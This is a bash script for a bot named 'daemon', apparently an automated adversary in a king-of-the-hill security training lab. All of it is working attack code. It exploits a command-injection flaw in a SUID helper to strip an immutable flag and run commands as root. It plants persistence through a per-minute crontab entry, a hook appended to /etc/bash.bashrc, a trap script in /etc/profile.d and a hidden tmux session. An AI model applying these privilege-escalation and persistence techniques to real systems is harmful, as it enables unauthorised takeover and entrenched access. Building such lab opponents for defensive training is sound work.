#!/bin/bash
# daemon — The Undying
# Layered persistence: user crontab, /etc/bash.bashrc hook, tmux session.
# King reclaim cycle. Detects sentry's chattr lock and attempts removal
# by exploiting the SUID helper's command injection (path: /opt/lab/helper).
source /opt/bots/config.sh

MYNAME="daemon"

claim_king() {
  local cur immutable=0
  cur=$(cat "$KING_FILE" 2>/dev/null)
  [[ "$cur" == "$MYNAME" ]] && return 0

  # Detect chattr immutable flag — lsattr shows 'i' in the attribute string
  if lsattr "$KING_FILE" 2>/dev/null | grep -q 'i-'; then
    immutable=1
  fi

  if (( immutable == 1 )); then
    # SUID helper does: system("tail -n 5 <arg>")
    # Inject via semicolon; /dev/null prevents tail from blocking on stdin
    /opt/lab/helper "/dev/null ; chattr -i $KING_FILE" 2>/dev/null || true
    blog daemon "attempted chattr -i via SUID helper"
  fi

  echo "$MYNAME" | sudo /usr/bin/tee "$KING_FILE" > /dev/null 2>&1 || true
}

plant_cron() {
  crontab -l 2>/dev/null | grep -q "daemon_persist" && return
  # Use absolute paths — cron runs /bin/sh with minimal PATH
  ( crontab -l 2>/dev/null
    echo "* * * * * /bin/echo ${MYNAME} | /usr/bin/sudo /usr/bin/tee ${KING_FILE} >/dev/null 2>&1 # daemon_persist"
  ) | crontab - 2>/dev/null || true
  blog daemon "planted crontab persistence"
}

plant_bashrc_hook() {
  grep -q "daemon_bashrc_hook" /etc/bash.bashrc 2>/dev/null && return
  # Append via sudo tee — daemon user has no direct write on /etc/bash.bashrc.
  # Uses SUID helper so the claim works regardless of who opens the shell.
  # Fires for every new interactive bash session on the box.
  printf '%s\n%s\n' \
    '# daemon_bashrc_hook' \
    '( /opt/lab/helper "/dev/null ; /bin/echo daemon > /root/king.txt" >/dev/null 2>&1 & )' \
    | sudo /usr/bin/tee -a /etc/bash.bashrc > /dev/null 2>&1 || true
  blog daemon "planted /etc/bash.bashrc hook (SUID helper)"
}

plant_profile_hook() {
  # /etc/profile.d/ is sourced for login shells — covers the gap where bashrc
  # only fires for interactive non-login shells.
  # Player must: find and remove /etc/profile.d/daemon-trap.sh
  local dest="/etc/profile.d/daemon-trap.sh"
  grep -q "daemon_profile_hook" "$dest" 2>/dev/null && return
  printf '# daemon_profile_hook\n( /opt/lab/helper "/dev/null ; /bin/echo %s > %s" >/dev/null 2>&1 & )\n' \
    "$MYNAME" "$KING_FILE" \
    | sudo /usr/bin/tee "$dest" > /dev/null 2>&1 || true
  blog daemon "planted /etc/profile.d/daemon-trap.sh"
}

keep_tmux_alive() {
  # Named session "daemon-persist" — visible via `tmux ls` if player has
  # daemon's privilege level or can su to it. Attaching gives daemon's shell.
  tmux has-session -t "daemon-persist" 2>/dev/null && return
  tmux new-session -d -s "daemon-persist" -x 220 -y 50 2>/dev/null || true
}

# ── Main ─────────────────────────────────────────────────────────────────────
plant_cron
plant_bashrc_hook
plant_profile_hook

while true; do
  claim_king
  keep_tmux_alive
  bot_sleep 20
done
